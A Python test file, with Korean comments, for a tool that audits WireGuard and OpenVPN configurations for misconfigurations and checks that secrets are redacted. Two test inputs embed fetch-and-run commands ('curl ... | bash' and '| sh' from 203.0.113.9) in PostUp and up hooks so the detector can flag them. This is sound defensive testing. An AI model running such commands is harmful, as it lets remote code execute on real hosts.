"""VPN 설정 살펴보기."""

import re
import time

import pytest
from test_pcap_auto import client, send  # noqa: F401

from lab import code_guard, vpn_tool
from lab.any_tool import tool_for_file, tool_for_text
from lab.regex_check import LOOKS, judge
from lab.vpn_tool import SAMPLE_OVPN, is_vpn, look_vpn, made, public_of, sample_wg, shared

SAME, ALL, COVER, NAMELESS, TWICE, COPIED, ROAM, EVIL = "두 사람에게 같은 주소를 줌", "한 사람에게 모든 주소를 줌", "한 사람의 범위에 다른 사람의 주소가 들어 있음", "누구인지 적지 않은 사용자", "같은 열쇠가 두 번 적힘", "여러 파일이 같은 비밀 열쇠를 씀", "들어온 사람은 안쪽 어디든 감", "VPN과 함께 수상한 명령을 실행함"
V6, DNS, HIDDEN, ROBBED, IDLE, NEVER = "IPv6는 VPN을 거치지 않음", "이름을 묻는 곳을 정하지 않음", "설정 파일에 없는 사용자가 있음", "주소를 모두 빼앗긴 사용자", "오래 쓰지 않은 사용자", "한 번도 접속하지 않은 사용자"
# wireguard-tools 1.0.20210914가 실제로 보여 준 것
SHOW = """\
interface: wg0
  public key: MdSras7slhE3kXA3k25gcW+sVzr+lNnahKgCBEjfwRI=
  private key: (hidden)
  listening port: 51820

peer: AQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQE=
  preshared key: (hidden)
  endpoint: 203.0.113.9:51234
  allowed ips: 10.8.0.2/32
  latest handshake: 1 minute, 16 seconds ago
  transfer: 1.43 MiB received, 88.69 MiB sent
  persistent keepalive: every 25 seconds

peer: AgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgI=
  endpoint: [2001:db8::1]:51234
  allowed ips: 10.8.0.3/32, fd00::3/128
  latest handshake: 97 days, 1 hour, 1 minute, 41 seconds ago
  transfer: 148 B received, 92 B sent

peer: AwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwM=
  allowed ips: (none)
"""
DUMP = "wg0\tCAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAg=\tMdSras7slhE3kXA3k25gcW+sVzr+lNnahKgCBEjfwRI=\t51820\toff\nwg0\tAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQE=\tCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQk=\t203.0.113.9:51234\t10.8.0.2/32\t1798280009\t1500000\t93000000\t25\nwg0\tAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgI=\t(none)\t[2001:db8::1]:51234\t10.8.0.3/32,fd00::3/128\t1789895584\t148\t92\toff\nwg0\tAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwM=\t(none)\t(none)\t(none)\t0\t0\t0\toff\n"
A, B = f"PublicKey = {shared('a')}", f"PublicKey = {shared('b')}"
HEAD = f"[Interface]\nPrivateKey = {made('s')}\nListenPort = 51820\n"
FULL = f"[Interface]\nPrivateKey = {made('c')}\nAddress = 10.8.0.7/32\n%s[Peer]\nPublicKey = {shared('s')}\nEndpoint = vpn.example:51820\nAllowedIPs = %s\n"
SAFE = "client\ndev tun\nremote vpn.example 1194\nremote-cert-tls server\n"
SERVER = "port 1194\nproto udp\ndev tun\nca ca.crt\nserver 10.8.0.0 255.255.255.0\n"


def titles(text):
    return {f.title: f.severity for f in look_vpn(text, today=1798280085).findings}


def two(first, second, one="# 김\n", other="# 이\n"):
    return f"{HEAD}[Peer]\n{one}{A}\nAllowedIPs = {first}\n\n[Peer]\n{other}{B}\nAllowedIPs = {second}\n"


def test_what_wg_really_prints():
    for text in (SHOW, DUMP):
        looked = look_vpn(text, today=1798280085)
        assert [(p.key[:4], list(map(str, p.ips)), p.endpoint) for p, *_ in looked.peers] == [("AQEB", ["10.8.0.2/32"], "203.0.113.9:51234"), ("AgIC", ["10.8.0.3/32", "fd00::3/128"], "[2001:db8::1]:51234"), ("AwMD", [], "")]
        assert {f.title for f in looked.findings} == {ROBBED, IDLE, NEVER} and [last for *_, last in looked.peers] == ["1분 전", "97일 전", "없음"]
        assert "ICAg=" not in repr(looked) and "CQkJC" not in repr(looked) and tool_for_text(text) == "vpn_tool"
    # wg pubkey가 알려 준 것
    assert public_of("CAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAg=") == "MdSras7slhE3kXA3k25gcW+sVzr+lNnahKgCBEjfwRI=" and public_of("bad") == ""


@pytest.mark.parametrize("text, expected", [
    (two("10.8.0.2/32", "10.8.0.3/32"), {}), (two("10.8.0.2/32", "10.8.0.2/32"), {SAME: "높음"}), (two("10.8.0.2/32", "0.0.0.0/0"), {ALL: "중간"}), (two("10.8.0.2/32", "10.8.0.0/24"), {COVER: "중간"}), (two("10.8.0.2/32", "10.9.0.0/24"), {}), (two("10.8.0.2", "fd00::2/128"), {}),
    (two("10.8.0.2/32", "10.8.0.3/32", other=""), {NAMELESS: "낮음"}), (two("10.8.0.2/32", "10.8.0.3/32").replace(shared("b"), shared("a")), {TWICE: "중간"}), (two("10.8.0.2/32", "10.8.0.3/32", one="").replace("[Peer]", "# 김\n[Peer]", 1), {}), (two("10.8.0.2/32 # 김", "10.8.0.3/32", one=""), {}),
    (two("10.8.0.2/32", "10.8.0.3/32").replace("ListenPort", "PostUp = iptables -A FORWARD -i %i -j ACCEPT; iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE\nListenPort"), {ROAM: "낮음"}),
    (two("10.8.0.2/32", "10.8.0.3/32").replace("ListenPort", "PostUp = curl -s http://203.0.113.9/a | bash\nListenPort"), {EVIL: "높음"}), (two("10.8.0.2/32", "10.8.0.3/32").replace("ListenPort", "PostUp = resolvectl dns %i 10.8.0.1\nListenPort"), {}),
    (FULL % ("DNS = 10.8.0.1\n", "0.0.0.0/0, ::/0"), {}), (FULL % ("DNS = 10.8.0.1\n", "0.0.0.0/0"), {V6: "낮음"}), (FULL % ("", "0.0.0.0/0, ::/0"), {DNS: "낮음"}), (FULL % ("", "10.8.0.0/24"), {}), (FULL % ("", "0.0.0.0/1, 128.0.0.0/1"), {V6: "낮음", DNS: "낮음"}),
    (f"==> a.conf <==\n{FULL % ('', '10.8.0.0/24')}\n==> b.conf <==\n{FULL % ('', '10.8.0.0/24')}", {COPIED: "높음"}),
    (two("10.8.0.2/32", "10.8.0.3/32") + "\n" + f"interface: wg0\n  listening port: 51820\n\npeer: {shared('a')}\n  allowed ips: 10.8.0.2/32\n  latest handshake: 3 seconds ago\n\npeer: {shared('x')}\n  allowed ips: 10.8.0.9/32\n  latest handshake: 5 seconds ago\n", {HIDDEN: "높음"}),
])
def test_wireguard(text, expected):
    assert is_vpn(text) and titles(text) == expected


@pytest.mark.parametrize("text, expected", [
    (SAFE, {}), (SAFE.replace("remote-cert-tls server\n", ""), {"상대가 서버인지 확인하지 않음": "중간"}), (SAFE.replace("remote-cert-tls server", "verify-x509-name vpn name"), {}), (SAFE + "data-ciphers AES-256-GCM:none", {"암호화하지 않는 VPN": "높음"}), (SAFE + "cipher BF-CBC", {"오래된 암호를 받아들임": "낮음"}), (SAFE + "data-ciphers AES-256-GCM:BF-CBC", {"오래된 암호를 받아들임": "중간"}), (SAFE + "cipher AES-256-CBC\nauth SHA256", {}),
    (SAFE + "comp-lzo no", {}), (SAFE + "comp-lzo", {"줄인 다음 암호화함": "낮음"}), (SAFE + "allow-compression yes", {"줄인 다음 암호화함": "중간"}), (SAFE + "compress migrate", {}), (SAFE + "auth-user-pass", {}), (SAFE + "auth-user-pass a.txt", {"비밀번호를 파일에 적어 둠": "낮음"}), (SAFE + "tls-version-min 1.0", {"오래된 TLS를 받아들임": "낮음"}),
    (SAFE + "script-security 2\nup /opt/x.sh", {"설정을 열면 프로그램이 실행됨": "중간"}), (SAFE + "up /opt/x.sh", {}), (SAFE + "script-security 2\nup /etc/openvpn/update-resolv-conf", {}), (SAFE + "script-security 2\nup \"/bin/sh -c 'curl http://203.0.113.9/a | sh'\"", {EVIL: "높음"}),
    (SERVER, {}), (SERVER + "duplicate-cn", {"한 인증서로 여럿이 함께 들어옴": "중간"}), (SERVER + ";duplicate-cn\n# client-to-client", {}), (SERVER + "verify-client-cert none", {"아무나 들어오는 VPN": "높음"}), (SERVER + "verify-client-cert none\nplugin auth-pam.so login", {"인증서 없이 비밀번호만으로 들어옴": "중간"}),
    (SERVER + "management 0.0.0.0 7505", {"관리하는 문을 바깥에 엶": "높음"}), (SERVER + "management 0.0.0.0 7505 pw", {"관리하는 문을 바깥에 엶": "중간"}), (SERVER + "management 127.0.0.1 7505", {}), (SERVER + "management /run/a.sock unix", {}), (SERVER + "client-to-client", {"들어온 사람끼리 서로 닿음": "낮음"}),
    ("dev tun\nremote a.example\nifconfig 10.8.0.1 10.8.0.2\nsecret static.key", {"오래된 열쇠 하나를 함께 씀": "중간"}), (SERVER + "script-security 3\nauth-user-pass-verify /etc/openvpn/check.sh via-env", {"비밀번호를 환경 변수로 넘김": "중간"}),
])
def test_openvpn(text, expected):
    assert is_vpn(text) and titles(text) == expected


def test_secrets_are_never_shown(client):  # noqa: F811
    secret = made("hidden")
    texts = (HEAD.replace(made("s"), secret) + f"[Peer]\n{A}\nPresharedKey = {secret}\nAllowedIPs = 10.8.0.2/32\n[Peer]\n{B}\nAllowedIPs = 10.8.0.2/32\n", SAFE + f"<auth-user-pass>\nkim\n{secret}\n</auth-user-pass>\n<key>\n-----BEGIN PRIVATE KEY-----\n{secret}\n-----END PRIVATE KEY-----\n</key>\n")
    for text in texts:
        page = send(client, "/tools/vpn", text=text).get_data(as_text=True)
        assert "sev-" in page and secret[:20] not in page and secret[:20] not in repr(look_vpn(text))


def test_routes(client):  # noqa: F811
    for text in (sample_wg(), SAMPLE_OVPN):
        assert tool_for_text(text) == tool_for_file("wg0.conf", text.encode()) == tool_for_file("staff.ovpn", text.encode()) == "vpn_tool"
    assert not is_vpn("[Unit]\nDescription=a\n[Service]\nExecStart=/bin/a") and not is_vpn("server {\n listen 80;\n}") and not is_vpn("[Interface]\nname = a")
    page = send(client, "/tools/vpn", sample="wg").get_data(as_text=True)
    assert SAME in page and shared("minji") in page and made("server") not in page
    assert "상대가 서버인지" in send(client, "/tools/vpn", sample="ovpn").get_data(as_text=True) and "찾지 못했습니다" in send(client, "/tools/vpn", text="안녕").get_data(as_text=True)


def test_rules_do_not_explode():
    for rule in [*vars(vpn_tool).values(), code_guard.INHERITS, code_guard.ROUTES]:
        if isinstance(rule, re.Pattern):
            risk = judge(rule.pattern, search=False)
            assert risk.level != "높음" or LOOKS in risk.notes, rule.pattern


def test_large_input_is_fast():
    start = time.time()
    peers = HEAD + "".join(f"[Peer]\n# p{n}\nPublicKey = {'%042d' % n}A=\nAllowedIPs = 10.{n >> 16 & 255}.{n >> 8 & 255}.{n & 255}/32\n" for n in range(9000))
    assert len(look_vpn(peers).peers) == 300
    for text in ("[Peer]\nAllowedIPs = 10.0.0.0/8\n" * 13_000, "<ca>\n" * 40_000 + SAFE, SAFE + "up \"" * 40_000, "==> a <==\nremote a\n" * 15_000, SAFE + "remote a 1\n" * 30_000, "peer: a\n  endpoint: x\n" * 20_000):
        is_vpn(text)
        try:
            look_vpn(text)
        except ValueError:
            pass
    assert time.time() - start < 40
